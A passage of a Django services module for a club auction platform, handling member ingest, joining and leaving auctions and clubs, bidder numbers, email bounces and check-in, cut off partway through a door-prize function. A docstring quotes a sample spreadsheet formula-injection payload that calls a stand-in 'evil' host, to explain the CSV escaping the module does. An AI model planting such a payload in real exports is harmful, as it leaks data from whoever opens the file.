"""Operations that are the same whoever asks: web page, API, app or assistant.

Views, the club API, mobile endpoints and ``palette_actions`` all call these, so a rule can't live
in only one of them. Permission checks are the caller's job.
"""

import logging
import re
from datetime import timedelta

from django.db import transaction
from django.db.models import Q
from django.utils import timezone

from .models import Auction, AuctionTOS, ClubHistory, ClubMember

logger = logging.getLogger(__name__)

# ClubMember fields accepted by API ingest. ``first_name``/``last_name`` are combined into ``name``.
INGEST_ALLOWED_FIELDS = frozenset({"name", "email", "phone_number", "address", "memo"})


def attachment_filename(value, fallback="download"):
    """Reduce a name to characters that are safe in a Content-Disposition header.

    A header value can't contain a control character: Django raises BadHeaderError, so a newline in
    a search query or a location name interpolated into ``filename=`` is a 500. Quotes and
    semicolons would end the filename early, and a slash would suggest a path.
    """
    cleaned = re.sub(r"[^A-Za-z0-9._-]+", "-", str(value or "")).strip("-._")
    return cleaned[:80] or fallback


#: Characters a spreadsheet treats as the start of a formula, plus the two whitespace characters
#: Excel skips before deciding.
_CSV_FORMULA_PREFIXES = ("=", "+", "-", "@", "\t", "\r")


def _unsigned(text):
    return text[1:] if text[:1] in ("+", "-") else text


def _is_digits(text):
    return text.isascii() and text.isdigit()


def _is_plain_number(text):
    """``-12``, ``+3.50``, ``.5``, ``1e3``: what a leading ``-`` or ``+`` almost always is here.

    Not a regex, because ``\\d+`` backtracking over a long run of digits is a ReDoS finding.
    """
    mantissa, has_exponent, exponent = text.lower().partition("e")
    if has_exponent and not _is_digits(_unsigned(exponent)):
        return False
    whole, _, fraction = _unsigned(mantissa).partition(".")
    return bool(whole or fraction) and all(not part or _is_digits(part) for part in (whole, fraction))


def csv_cell(value):
    """One CSV cell, safe to open in a spreadsheet.

    Excel, Sheets and LibreOffice run a cell beginning ``=``, ``+``, ``-`` or ``@`` as a formula, so
    a lot named ``=HYPERLINK("https://evil/"&A1,"Open")`` fires when an organizer opens the export.
    Prefixing a single quote makes it text; the quote is not shown in the cell.

    A cell that is only a number is left alone. ``-`` heads the prefix list, and money in these
    exports goes negative -- an expense in the treasurer report, an invoice the club owes -- so
    quoting those would turn every such column into text and stop it adding up, which is the one
    thing a treasurer opens the file to do. A number is not a formula.
    """
    if value is None:
        return ""
    text = str(value)
    if text.startswith(_CSV_FORMULA_PREFIXES) and not _is_plain_number(text):
        return "'" + text
    return text


def csv_writer(fileobj, **kwargs):
    """``csv.writer`` that puts every cell through :func:`csv_cell`.

    A wrapper rather than escaping at each ``writerow``: there are nine exports and the next one
    should not have to remember.
    """
    import csv as _csv

    writer = _csv.writer(fileobj, **kwargs)

    class _SafeWriter:
        def writerow(self, row):
            return writer.writerow([csv_cell(cell) for cell in row])

        def writerows(self, rows):
            for row in rows:
                self.writerow(row)

    return _SafeWriter()


def map_fields(data: dict, api_key) -> dict:
    """Rename incoming keys by this key's ClubAPIKeyFieldMap; ``first_name``/``last_name`` become ``name``
    unless ``name`` is set.
    """
    mapping = {m.external_field: m.internal_field for m in api_key.field_mappings.all()}
    result = {mapping.get(k, k): v for k, v in data.items()}

    first = (result.pop("first_name", "") or "").strip()
    last = (result.pop("last_name", "") or "").strip()
    if not result.get("name") and (first or last):
        result["name"] = f"{first} {last}".strip()

    return result


def create_club_member_from_api(validated_data: dict, club, api_key):
    """Create a ClubMember from API data, skipping duplicate emails. Logs history, touches
    ``api_key.last_used_at``. Returns (member, created).
    """
    email = validated_data.get("email", "")
    member = None

    if email:
        member = ClubMember.objects.filter(club=club, email=email, is_deleted=False).first()

    created = member is None
    if created:
        member = ClubMember(club=club, source=api_key.name, added_by=None)
        for field, value in validated_data.items():
            if field in INGEST_ALLOWED_FIELDS:
                setattr(member, field, value)
        member.save()

    label = "Added" if created else "Duplicate skipped for"
    ClubHistory.objects.create(
        club=club,
        user=None,
        action=f"{label} member via API [{api_key.prefix}] ({api_key.name}): {member}",
        applies_to="MEMBERS",
        member=member,
    )

    api_key.last_used_at = timezone.now()
    api_key.save(update_fields=["last_used_at"])

    return member, created


# ---------------------------------------------------------------------------
# Participants in a club-managed auction
# ---------------------------------------------------------------------------
#
# The ClubMember owns the bidder number and permissions; every AuctionTOS is its shadow. Every path
# that adds someone must find or create the member and copy those down. Creating a ClubMember also
# creates its shadow TOS (signals.propagate_clubmember_to_shadow_tos), so a caller with no TOS yet
# ensures the member and adopts the shadow (existing_tos_for_club_member); one with a TOS lets
# AuctionTOS.save() merge the shadow away.


#: An argument left out: keep what the code would otherwise set.
_KEEP = object()


def ensure_club_member(
    auction, *, user=None, name="", email="", phone_number="", address="", bidder_number="", admin_edited=True
):
    """Find or create the ClubMember for a participant in *auction*; return (member, created).

    Matches by user, then email, and links *user* to an email-only member. A new member gets
    *bidder_number* if free in the club, else a generated one, and a history line. ``(None, False)``
    for a plain auction. ``admin_edited=False`` marks a self-signup row as the member's own, so account
    deletion removes it; existing rows are untouched.
    """
    if not auction.is_club_managed:
        return None, False
    return find_or_create_club_member(
        auction.club,
        auction,
        user=user,
        name=name,
        email=email,
        phone_number=phone_number,
        address=address,
        bidder_number=bidder_number,
        admin_edited=admin_edited,
    )


def find_or_create_club_member(
    club,
    auction,
    *,
    user=None,
    name="",
    email="",
    phone_number="",
    address="",
    bidder_number="",
    admin_edited=True,
    added_by=_KEEP,
    bidding_allowed=_KEEP,
    selling_allowed=_KEEP,
    send_welcome_email=_KEEP,
):
    """:func:`ensure_club_member` for *club*, whether or not *auction* is club-managed yet: *auction* is only
    where the person came from (the source, the approved-sellers rules). ``added_by``, the two permissions and
    ``send_welcome_email``, when given, are set on a new member in its one save; the last overrides the
    auction's ``send_club_welcome_letter``.
    """
    member = None
    if user is not None:
        member = ClubMember.objects.filter(club=club, user=user, is_deleted=False).first()
    if member is None and email:
        member = ClubMember.objects.filter(club=club, email__iexact=email, is_deleted=False).first()
    created = False
    if member is None:
        if not name or name == "Unknown":
            # Don't carry AuctionTOS's "Unknown" placeholder name into the club.
            name = (user.get_full_name() or user.username) if user else name
        member = ClubMember(
            club=club,
            user=user,
            name=name or "",
            email=email or (user.email if user else "") or "",
            phone_number=phone_number or "",
            address=address or "",
            source=str(auction.title)[:200],
            added_by=user if added_by is _KEEP else added_by,
            admin_edited=admin_edited,
            # Held back from a participant until they first pay (ClubMember.welcome_after_first_payment).
            send_welcome_email=auction.send_club_welcome_letter if send_welcome_email is _KEEP else send_welcome_email,
        )
        # A vetted auction must not grant selling through the back door.
        if auction.only_approved_sellers:
            member.selling_allowed = False
        if auction.only_approved_bidders:
            member.bidding_allowed = False
        if bidding_allowed is not _KEEP:
            member.bidding_allowed = bidding_allowed
        if selling_allowed is not _KEEP:
            member.selling_allowed = selling_allowed
        if bidder_number and not ClubMember.objects.filter(club=club, bidder_number=bidder_number).exists():
            # Club-unique, so only when free.
            member.bidder_number = bidder_number
        member.save()
        created = True
    elif member.user_id is None and user is not None:
        member.user = user
        member.save(update_fields=["user"])
    if not member.bidder_number:
        member.generate_bidder_number(save=True)
    if created:
        ClubHistory.objects.create(
            club=club,
            user=member.user,
            applies_to="MEMBERS",
            action=f"{member.name} joined via auction '{auction.title}'",
            member=member,
        )
    return member, created


# How long a bounce holds back joining, unless the address is verified again sooner.
EMAIL_BOUNCE_RECENT_DAYS = 90
# SES bounces that are the address's fault. A full inbox is a soft (Transient) bounce, and the reason
# for the gate; a message too large or content rejected says nothing about the inbox.
# SES's Transient "General" also covers outages and greylisting, so a whole batch would be gated at once.
REVERIFY_TRANSIENT_SUBTYPES = frozenset({"MailboxFull"})
# Hide My Email: bounces when forwarding is off, and then no verification email can reach them either.
PRIVATE_RELAY_SUFFIX = "@privaterelay.appleid.com"


def bounce_means_reverify(bounce_obj):
    """Whether an SES bounce notification should make its recipients verify their address again."""
    bounce_type = (bounce_obj or {}).get("bounceType")
    if bounce_type == "Permanent":
        return True
    return bounce_type == "Transient" and (bounce_obj or {}).get("bounceSubType") in REVERIFY_TRANSIENT_SUBTYPES


def record_email_bounce(emails, when=None):
    """Date the bounce on every account whose address is one of *emails*."""
    from .models import UserData

    emails = [email for email in emails if email and not email.lower().endswith(PRIVATE_RELAY_SUFFIX)]
    if not emails:
        return 0
    query = Q()
    for email in emails:
        query |= Q(user__email__iexact=email)
    return UserData.objects.filter(query).update(email_bounced_on=when or timezone.now())


def needs_email_reverification(user):
    """True when mail to *user*'s address bounced in the last ``EMAIL_BOUNCE_RECENT_DAYS``.

    The way out is the link ``ReverifyEmailView`` emails, or confirming a new address through allauth
    (``signals.clear_email_bounce_on_new_address``); both call ``clear_email_bounce``.
    """
    if not getattr(user, "is_authenticated", False) or not user.email:
        return False
    bounced_on = getattr(getattr(user, "userdata", None), "email_bounced_on", None)
    return bool(bounced_on and bounced_on > timezone.now() - timedelta(days=EMAIL_BOUNCE_RECENT_DAYS))


def clear_email_bounce(user):
    """*user* proved their address takes mail again: lift the join gate and their red envelopes.

    allauth's own verified flag is never touched: unverifying it would
    lock them out of signing in, and the app's Google sign-in would take an unverified address for a
    squatter's and remove the password.
    """
    from .models import UserData

    UserData.objects.filter(user=user).exclude(email_bounced_on=None).update(email_bounced_on=None)
    if user.email:
        AuctionTOS.objects.filter(email__iexact=user.email, email_address_status="BAD").update(
            email_address_status="VALID"
        )
        ClubMember.objects.filter(email__iexact=user.email, is_deleted=False, email_address_status="BAD").update(
            email_address_status="VALID"
        )


def join_blocked_by_bounce(user, auction):
    """Whether joining *auction* must wait for *user* to verify their email again.

    Never for someone already in it: an organizer who added them sees the red envelope instead.
    """
    if not needs_email_reverification(user):
        return False
    already_in = Q(user=user)
    if user.email:
        already_in |= Q(email__iexact=user.email)
    return not AuctionTOS.objects.filter(already_in, auction=auction).exists()


def join_auction(user, auction, pickup_location, *, time_spent_reading_rules=0, hold_for_second_pickup=None):
    """Sign ``user`` up for ``auction``, or update their existing record.

    Shared by the Join button and the assistant. Returns ``(tos, created, problem)``; ``problem`` is
    ``""``, ``"name"``, ``"phone_number"``, ``"address"`` or ``"email"``: a missing detail the caller
    words its own way; ``"email"`` sends them to ``reverify_email``. A name a club already typed for
    them is taken from that row instead of asked for (``signals.fill_name_from_rows``). ``hold_for_second_pickup`` (None leaves it alone) can
    always be turned off, but only turned on where the location has a second pickup time and the person
    has no lots to sell.
    """
    from django.utils import timezone as django_timezone

    if join_blocked_by_bounce(user, auction):
        return None, False, "email"
    from auctions.signals import fill_name_from_rows

    # The organizer needs to know who this is; if a club wrote it down already, that does.
    if not fill_name_from_rows(user) and not AuctionTOS.objects.filter(user=user, auction=auction).exists():
        return None, False, "name"
    userdata = user.userdata
    if auction.require_phone_number and not userdata.phone_number:
        return None, False, "phone_number"
    if pickup_location is not None and pickup_location.pickup_by_mail and not userdata.address:
        return None, False, "address"

    from django.db import transaction

    # One join at a time per auction: the row lock stops two joins from both creating the row or the number.
    with transaction.atomic():
        Auction.objects.select_for_update().get(pk=auction.pk)
        find_by_email = AuctionTOS.objects.filter(email=user.email, auction=auction).first() if user.email else None
        is_new_join = False
        if find_by_email:
            # Added by email before signing in and also joined by user id: keep the oldest, fold the other.
            existing_by_user = (
                AuctionTOS.objects.filter(user=user, auction=auction).exclude(pk=find_by_email.pk).first()
            )
            if existing_by_user:
                if (
                    find_by_email.createdon
                    and existing_by_user.createdon
                    and find_by_email.createdon < existing_by_user.createdon
                ):
                    canonical, duplicate = find_by_email, existing_by_user
                else:
                    canonical, duplicate = existing_by_user, find_by_email
                # An organizer's row in the pair means it isn't theirs alone to leave.
                joined_both = canonical.created_by_joining and duplicate.created_by_joining
                canonical.merge_duplicate(duplicate, reason="duplicate detected on join")
                obj = canonical
                obj.created_by_joining = joined_both
            else:
                obj = find_by_email
                obj.user = user
        else:
            obj, is_new_join = AuctionTOS.objects.get_or_create(
                user=user,
                auction=auction,
                defaults={
                    "pickup_location": pickup_location,
                    # Seed the email so save()'s email-change guard doesn't unlink the user. ``None``,
                    # not "", keeps the email__isnull admin filter working.
                    "email": user.email or None,
                    "created_by_joining": True,
                },
            )
        if pickup_location is not None:
            obj.pickup_location = pickup_location
            obj.pickup_location_confirmed = True
        if obj.pickup_location and obj.pickup_location.pickup_by_mail and not userdata.address:
            return None, False, "address"
        if hold_for_second_pickup is not None:
            obj.hold_for_second_pickup = bool(
                hold_for_second_pickup
                and obj.can_hold_for_second_pickup
                and (obj.hold_for_second_pickup or not obj.lots_qs.exists())
            )
        elif obj.hold_for_second_pickup and not obj.can_hold_for_second_pickup:
            obj.hold_for_second_pickup = False
        obj.time_spent_reading_rules = max(obj.time_spent_reading_rules or 0, time_spent_reading_rules or 0)
        # Joining means not manually added, whoever created the row.
        obj.manually_added = False
        if obj.email_address_status == "UNKNOWN":
            obj.email_address_status = "VALID"
        if not obj.name or obj.name == "Unknown":
            obj.name = f"{user.first_name} {user.last_name}".strip()
        if not obj.email:
            obj.email = user.email
        if not obj.phone_number:
            obj.phone_number = userdata.phone_number
        if not obj.address:
            obj.address = userdata.address
        if auction.is_club_managed:
            # The club owns the number and permissions; shared with the app's proximity join.
            club_member, member_created = ensure_club_member(
                auction,
                user=user,
                name=obj.name,
                email=obj.email,
                phone_number=obj.phone_number or "",
                address=obj.address or "",
                admin_edited=False,
            )
            apply_club_member_to_tos(auction, obj, club_member)
            if member_created and is_new_join:
                obj.joined_into_club = True
        obj.save()
        userdata.last_auction_used = auction
        userdata.last_activity = django_timezone.now()
        userdata.save()
        if auction.is_club_managed and obj.clubmember_id:
            obj.clubmember.update_last_club_activity()
        if is_new_join:
            auction.create_history(
                applies_to="USERS",
                action=f"{obj.name} has joined this auction",
                user=user,
            )
        return obj, is_new_join, ""


LEAVE_REFUSALS = {
    "added": "An organizer added you, so only an organizer can take you out.",
    "activity": "You've already taken part in this auction, so only an organizer can take you out.",
}


def _has_activity(tos):
    """Anything beyond the join on *tos*: what makes leaving an organizer's job."""
    from .models import Bid, InvoiceAdjustment, InvoicePayment, Lot, PickupLocation, VolunteerSignup

    lots = Lot.objects.filter(Q(auctiontos_seller=tos) | Q(auctiontos_winner=tos))
    return bool(
        tos.is_admin
        or tos.checked_in
        or tos.door_prize_called
        # A lot they added and deleted unsold is the only one that doesn't count.
        or lots.exclude(is_deleted=True, auctiontos_winner__isnull=True).exists()
        or (tos.user_id and Bid.objects.filter(user_id=tos.user_id, lot_number__auction=tos.auction_id).exists())
        or InvoiceAdjustment.objects.filter(invoice__auctiontos_user=tos).exists()
        or InvoicePayment.objects.filter(invoice__auctiontos_user=tos).exists()
        or VolunteerSignup.objects.filter(auctiontos=tos).exists()
        or PickupLocation.objects.filter(contact_person=tos).exists()
    )


def leave_auction_problem(tos):
    """Why *tos* can't take itself out of its auction, or ``""`` when it can; ``LEAVE_REFUSALS`` words it.

    Leaving undoes a join and nothing more: ``"added"`` unless the person's own Join made the row
    (``created_by_joining``; joining a row an organizer made doesn't count), ``"activity"`` once
    anything else hangs off it. Either way the organizer sorts out the records.
    """
    if not tos.created_by_joining:
        return "added"
    if _has_activity(tos):
        return "activity"
    return ""


def membership_made_by_joining(tos):
    """The ClubMember that *tos*'s own join created, still unpaid and unused, or None.

    Undoing that join undoes the membership too (Ira, 2026-10-16), along with the shadow rows it got in
    the club's other auctions. Anything an admin touched, any dues, points or payments, or any activity
    in another auction keeps it.
    """
    member = tos.clubmember
    if (
        not tos.joined_into_club
        or member is None
        or member.is_deleted
        or member.admin_edited
        or member.has_ever_paid
        or any(getattr(member, f.name) for f in member._meta.fields if f.name.startswith("permission_"))
        or member.bap_awards.exists()
        or member.payments.exists()
        or member.invoices.exclude(auctiontos_user=tos).exists()
    ):
        return None
    for other in AuctionTOS.objects.filter(clubmember=member).exclude(pk=tos.pk):
        if not other.manually_added or _has_activity(other):
            return None
    return member


def leave_auction(tos):
    """Delete *tos* if :func:`leave_auction_problem` still allows it; returns the problem, ``""`` once gone.

    Checked again under a row lock so a double submit can't delete twice. An empty invoice goes with it,
    and so does a membership the join created (:func:`membership_made_by_joining`).
    """
    from django.db import transaction

    with transaction.atomic():
        locked = AuctionTOS.objects.select_for_update().filter(pk=tos.pk).first()
        if locked is None:
            return ""
        problem = leave_auction_problem(locked)
        if problem:
            return problem
        member = membership_made_by_joining(locked)
        auction = locked.auction
        auction.create_history(applies_to="USERS", action=f"{locked.name} has left this auction", user=locked.user)
        locked.delete()
        if member is not None:
            for shadow in AuctionTOS.objects.filter(clubmember=member).select_related("auction"):
                shadow.auction.create_history(
                    applies_to="USERS", action=f"{shadow.name} left {member.club}", user=member.user
                )
                shadow.delete()
            member.is_deleted = True
            member.save(update_fields=["is_deleted"])
            ClubHistory.objects.create(
                club=member.club,
                user=member.user,
                action=f"{member.name} left via auction '{auction.title}', which had made them a member",
                applies_to="MEMBERS",
                member=member,
            )
    return ""


LEAVE_CLUB_REFUSALS = {
    "paid": "Your membership is paid up, so you can't leave until it runs out.",
    "only_admin": "You're the club's only admin, so make someone else an admin before you leave.",
}


def leave_club_problem(member, *, lock=False):
    """Why *member* can't leave their club, as a ``LEAVE_CLUB_REFUSALS`` key, or ``""`` when they can.

    With ``lock``, inside a transaction, the club's other admin rows are locked before they are counted,
    so two admins leaving at once can't both see the other still there.
    """
    if member.is_paid_member:
        return "paid"
    if member.permission_admin:
        others = ClubMember.objects.filter(club=member.club_id, permission_admin=True, is_deleted=False).exclude(
            pk=member.pk
        )
        if lock:
            others = others.select_for_update()
            # Evaluated, so the locks are taken now.
            if not list(others.values_list("pk", flat=True)):
                return "only_admin"
            return ""
        if not others.exists():
            return "only_admin"
    return ""


def _row_outlives_leaving_the_club(tos):
    """Whether a participant row stays when its person leaves the club: one the club made by hand, one with
    an invoice, and anything somebody took part in (lots, bids and payments on it are records).

    A club-managed auction's shadow row is not made by hand, though it says it is: every shadow is written
    with ``manually_added`` set, and it exists only because of the membership.
    """
    from .models import Invoice

    is_shadow = bool(tos.clubmember_id) and tos.auction.is_club_managed
    made_by_hand = bool(tos.manually_added) and not is_shadow
    return made_by_hand or Invoice.objects.filter(auctiontos_user=tos).exists() or _has_activity(tos)


def leave_club(member):
    """Take *member*'s own membership away: ``""`` once gone, else the ``LEAVE_CLUB_REFUSALS`` key.

    The member is deactivated, as when an organizer removes them. Only the rows the membership made go:
    those linked through ``clubmember``, a club-managed auction's shadow rows. The person's own sign-ups
    to the club's auctions are theirs and stay, as do rows the club added by hand, rows with an invoice
    and anything somebody took part in. Checked again under a row lock so a double submit can't leave
    twice.
    """
    from django.db import transaction

    with transaction.atomic():
        locked = ClubMember.objects.select_for_update().select_related("club").filter(pk=member.pk).first()
        if locked is None or locked.is_deleted:
            return ""
        problem = leave_club_problem(locked, lock=True)
        if problem:
            return problem
        club = locked.club
        removed = 0
        for tos in AuctionTOS.objects.filter(clubmember=locked).select_related("auction"):
            if _row_outlives_leaving_the_club(tos):
                continue
            tos.auction.create_history(applies_to="USERS", action=f"{tos.name} left {club}", user=locked.user)
            tos.delete()
            removed += 1
        locked.is_deleted = True
        locked.save(update_fields=["is_deleted"])
        ClubHistory.objects.create(
            club=club,
            user=locked.user,
            action=f"{locked.display_name} left the club",
            applies_to="MEMBERS",
            member=locked,
        )
    return ""


def paid_club_for(tos):
    """The club whose dues *tos*'s person has paid, for the "leaving doesn't refund it" line, or None."""
    if not tos.auction.is_club_managed:
        return None
    member = tos.club_member_record
    return tos.auction.club if member and member.is_paid_member else None


def existing_tos_for_club_member(auction, member):
    """The participant row already linked to *member* in *auction*, or None.

    Creating a member creates its shadow, so adopt it: a second row means two invoices. None when
    there is nothing to adopt (e.g. the auction is already invoiced).
    """
    if member is None or not auction.is_club_managed:
        return None
    return AuctionTOS.objects.filter(auction=auction, clubmember=member).order_by("createdon").first()


CLUB_MANAGED_MODES = ("all", "checkin")


def club_managed_auctions_for(club):
    """Every club-managed auction of *club*, finished ones included: where a new member gets a shadow row,
    so where their bidder number must be free. One definition for the form's warning and the save.
    """
    return Auction.objects.filter(
        club=club,
        is_deleted=False,
        manage_users_through_club__in=CLUB_MANAGED_MODES,
    )


def member_holding_bidder_number(club, number, *, exclude_member=None):
    """The other ``ClubMember`` in *club* with bidder *number*, or ``None``.

    Soft-deleted members are included on purpose: they keep their number, the writers below displace
    them by it, and reactivating one must not produce a duplicate.
    """
    number = (number or "").strip()
    if not number or club is None:
        return None
    members = ClubMember.objects.filter(club=club, bidder_number=number)
    if exclude_member is not None and exclude_member.pk:
        members = members.exclude(pk=exclude_member.pk)
    return members.first()


def bidder_number_conflict(number, *, auction=None, club=None, exclude_member=None, exclude_tos=None):
    """Who already holds bidder *number* in the scope it is about to occupy, or ``None``.

    The one definition of "taken" for form validation. There is no database constraint to lean on:
    MariaDB silently creates nothing for a conditional ``UniqueConstraint`` (Django's W036), so the
    rule has to be checked before the write. Generation checks the same scopes -- see
    :func:`free_bidder_number_for`.

    Which scope applies follows who owns the number:

    * An **unmanaged auction** owns its own numbers, so only its other ``AuctionTOS`` rows matter.
    * A **club-managed** auction doesn't -- the ``ClubMember`` owns it, and it is copied to a shadow
      row in every club-managed auction. So the club's members are checked too, or a number free in
      this auction alone would displace somebody the next time the member syncs.

    A member's own shadow rows never count against them. Returns the ``ClubMember`` or ``AuctionTOS``
    holding the number, so the caller can name them.
    """
    number = (number or "").strip()
    if not number:
        return None

    member = exclude_member or getattr(exclude_tos, "clubmember", None)
    # Only consult the club when the number really is club-owned; an unmanaged auction that happens
    # to belong to a club keeps its numbers to itself.
    if club is None and auction is not None and auction.is_club_managed:
        club = auction.club
    if club is None and member is not None:
        club = member.club

    holder = member_holding_bidder_number(club, number, exclude_member=member)
    if holder:
        return holder

    if auction is not None:
        rows = AuctionTOS.objects.filter(auction=auction, bidder_number=number)
    elif club is not None:
        rows = AuctionTOS.objects.filter(auction__in=club_managed_auctions_for(club), bidder_number=number)
    else:
        return None
    if exclude_tos is not None and exclude_tos.pk:
        rows = rows.exclude(pk=exclude_tos.pk)
    if member is not None and member.pk:
        rows = rows.exclude(clubmember_id=member.pk)
    return rows.select_related("clubmember").first()


def bidder_number_taken_message(holder):
    """The form error for a :func:`bidder_number_conflict` holder, naming them where we can."""
    name = (getattr(holder, "name", "") or "").strip()
    if isinstance(holder, ClubMember):
        return f"{name or 'Another member'} already has this bidder number in this club"
    return f"{name or 'Somebody else'} already has this bidder number in this auction"


def club_managed_shadows_for(member):
    """Every ``AuctionTOS`` that is *member*, across club-managed auctions, finished ones included.

    Member and shadows share one name, email, address and bidder number (:func:`sync_member_to_shadows`).
    Only ``checked_in``, the invoice and reminder flags are per auction.
    """
    return AuctionTOS.objects.filter(
        clubmember=member,
        auction__manage_users_through_club__in=CLUB_MANAGED_MODES,
    ).select_related("auction", "clubmember")


def _member_auction_ids(member):
    return list(club_managed_shadows_for(member).values_list("auction_id", flat=True))


def free_bidder_number_for(member, *, avoid=(), preferred=None):
    """A bidder number free in *member*'s club and every auction they're in. *avoid* counts as taken.

    *preferred* seeds the search when the member has no number yet -- their account's
    ``preferred_bidder_number``. Their current number always wins over it, so renumbering a member
    who already has one displaces as few people as possible.
    """
    from .models import _generate_unique_bidder_number

    avoid = {str(value).strip() for value in avoid if str(value).strip()}
    auction_ids = _member_auction_ids(member)

    def is_taken(candidate):
        if candidate in avoid:
            return True
        if (
            ClubMember.objects.filter(club_id=member.club_id, bidder_number=candidate)
            .exclude(pk=member.pk or 0)
            .exists()
        ):
            return True
        return (
            AuctionTOS.objects.filter(auction_id__in=auction_ids, bidder_number=candidate)
            .exclude(clubmember_id=member.pk)
            .exists()
        )

    return _generate_unique_bidder_number(
        is_taken=is_taken,
        # Keep their existing number when still free: displace people as little as possible.
        preferred=(member.bidder_number or "").strip() or preferred or None,
        phone=member.phone_number,
        address=member.address,
    )


def clear_bidder_number_in(auction, number, *, keep_tos=None, acting_user=None, _seen=None):
    """Move everyone except *keep_tos* off bidder *number* in *auction*.

    A displaced club member is renumbered everywhere; a row with no member only here. Each move is
    recorded in the auction history.
    """
    from .models import _generate_unique_bidder_number

    number = (number or "").strip()
    if not number:
        return
    _seen = set() if _seen is None else _seen
    rows = AuctionTOS.objects.filter(auction=auction, bidder_number=number).select_related("clubmember")
    if keep_tos is not None and keep_tos.pk:
        rows = rows.exclude(pk=keep_tos.pk)
    for row in rows:
        if row.clubmember_id and row.clubmember_id not in _seen:
            replacement = free_bidder_number_for(row.clubmember, avoid=[number])
            set_member_bidder_number(row.clubmember, replacement, acting_user=acting_user, _seen=_seen)
        else:
            replacement = _generate_unique_bidder_number(
                is_taken=lambda candidate, row=row: (
                    candidate == number
                    or AuctionTOS.objects.filter(auction=auction, bidder_number=candidate).exclude(pk=row.pk).exists()
                ),
                phone=row.phone_number,
                address=row.address,
            )
            AuctionTOS.objects.filter(pk=row.pk).update(bidder_number=replacement)
        auction.create_history(
            applies_to="USERS",
            action=f"Bidder number {number} was given to somebody else, so {row.name} is now {replacement}",
            user=acting_user,
        )


def set_member_bidder_number(member, number, *, acting_user=None, _seen=None):
    """Give *member* bidder number *number* in the club and every auction they're in.

    The one writer of bidder numbers in club-managed mode; the current holder is moved off first.
    ``update()`` rather than ``save()`` to avoid re-entering the post_save signal; ``_seen`` stops a
    displacement chain moving anyone twice.
    """
    number = (number or "").strip()
    if not number or member is None:
        return
    _seen = set() if _seen is None else _seen
    if member.pk in _seen:
        return
    _seen.add(member.pk)
    # Club scope first. Nothing in the database enforces this -- a conditional UniqueConstraint
    # creates no index on MariaDB (W036) -- so displacing the current holder here, and rejecting in
    # the forms (services.bidder_number_conflict), is the whole of the rule.
    for other in ClubMember.objects.filter(club_id=member.club_id, bidder_number=number).exclude(pk=member.pk):
        set_member_bidder_number(
            other, free_bidder_number_for(other, avoid=[number]), acting_user=acting_user, _seen=_seen
        )
    ClubMember.objects.filter(pk=member.pk).update(bidder_number=number)
    member.bidder_number = number
    for shadow in club_managed_shadows_for(member):
        clear_bidder_number_in(shadow.auction, number, keep_tos=shadow, acting_user=acting_user, _seen=_seen)
        AuctionTOS.objects.filter(pk=shadow.pk).update(bidder_number=number)


def bidder_number_holder_in(auction, number, *, exclude_tos=None):
    """Who holds bidder *number* in *auction*, or None. For warnings only; the number always goes where sent."""
    number = (number or "").strip()
    if not number:
        return None
    others = AuctionTOS.objects.filter(auction=auction, bidder_number=number).select_related("clubmember")
    if exclude_tos is not None and exclude_tos.pk:
        others = others.exclude(pk=exclude_tos.pk)
    return others.first()


#: The fields a club member and their participant rows share; everything a person types.
SHARED_MEMBER_FIELDS = ("name", "email", "phone_number", "address")


def shared_member_values(member):
    """*member*'s shared details, truncated to ``AuctionTOS`` widths (name 181 vs 200). ``update()``
    isn't validated, so an over-long name would raise DataError 1406 on every later save.
    """
    values = {}
    for field in SHARED_MEMBER_FIELDS:
        limit = AuctionTOS._meta.get_field(field).max_length
        value = getattr(member, field, None) or ""
        values[field] = value[:limit] if limit else value
    return values


def sync_member_to_shadows(member, *, acting_user=None):
    """Push *member*'s shared details onto every participant row.

    ``update()``, not ``save()``, which would merge same-email rows. Email status is cleared too, so an
    old bounce doesn't suppress mail to a corrected address.
    """
    values = shared_member_values(member)
    for shadow in club_managed_shadows_for(member):
        update = {field: value for field, value in values.items() if (getattr(shadow, field, None) or "") != value}
        if not update:
            continue
        if "email" in update:
            update["email_address_status"] = "UNKNOWN"
            clash = (
                AuctionTOS.objects.filter(auction_id=shadow.auction_id, email__iexact=update["email"])
                .exclude(pk=shadow.pk)
                .exists()
            )
            if clash:
                logger.warning(
                    "AuctionTOS pk=%s now shares its email with another row in auction pk=%s",
                    shadow.pk,
                    shadow.auction_id,
                )
        AuctionTOS.objects.filter(pk=shadow.pk).update(**update)


def apply_club_member_to_tos(auction, tos, member):
    """Copy *member*'s bidder number and permissions onto *tos* without saving. No-op if not club-managed."""
    if member is None or not auction.is_club_managed:
        return tos
    tos.clubmember = member
    number = (member.bidder_number or "").strip()
    if number:
        clear_bidder_number_in(auction, number, keep_tos=tos)
        tos.bidder_number = number
    # Not contact details: the caller set those from what the admin typed. They flow up to the member
    # through signals.sync_auctiontos_up_to_clubmember on save.
    if auction.use_check_in_mode and not tos.checked_in:
        # Check-in mode: bidding comes from checking in, as in propagate_clubmember_to_shadow_tos.
        tos.bidding_allowed = False
    else:
        tos.bidding_allowed = member.bidding_allowed
    tos.selling_allowed = member.selling_allowed
    return tos


def check_in_auctiontos(tos, *, acting_user, bidder_number="", note=""):
    """Check a participant in: stamp ``checked_in``, allow bidding, optionally set a bidder number.

    Shared by the check-in modal and the palette. Idempotent apart from the history line. ``note`` is
    appended to it so assistant check-ins show in ``recent_changes``. Returns the ``AuctionTOS``.
    """
    bidder_number = (bidder_number or "").strip()
    update_fields = []
    if not tos.checked_in:
        tos.checked_in = timezone.now()
        update_fields.append("checked_in")
    if not tos.bidding_allowed:
        tos.bidding_allowed = True
        update_fields.append("bidding_allowed")
    if update_fields:
        tos.save(update_fields=update_fields)
    if bidder_number and bidder_number != tos.bidder_number:
        tos.force_set_bidder_number(bidder_number, acting_user=acting_user)
    tos.auction.create_history(
        applies_to="USERS",
        action=f"Checked in {tos.name}{f' {note}' if note else ''}",
        user=acting_user,
    )
    return tos


def undo_check_in_auctiontos(tos, *, acting_user, note=""):
    """Undo a check-in: clear ``checked_in`` and record it. Leaves ``bidding_allowed`` alone, since other
    things grant it too.
    """
    if tos.checked_in:
        tos.checked_in = None
        tos.save(update_fields=["checked_in"])
    tos.auction.create_history(
        applies_to="USERS",
        action=f"Undid the check-in for {tos.name}{f' {note}' if note else ''}",
        user=acting_user,
    )
    return tos


def draw_door_prize(auction, *, acting_user):
    """Pick a random checked-in participant without a door prize, or None.

    Shared by the door-prize page and the palette. ``secrets.choice`` so "was it rigged?" has an answer.
    """
    import secrets

    candidate_ids = list(
        AuctionTOS.objects.filter(
            auction=auction,
            checked_in__isnull=False,
            door_prize_called__isnull=True,
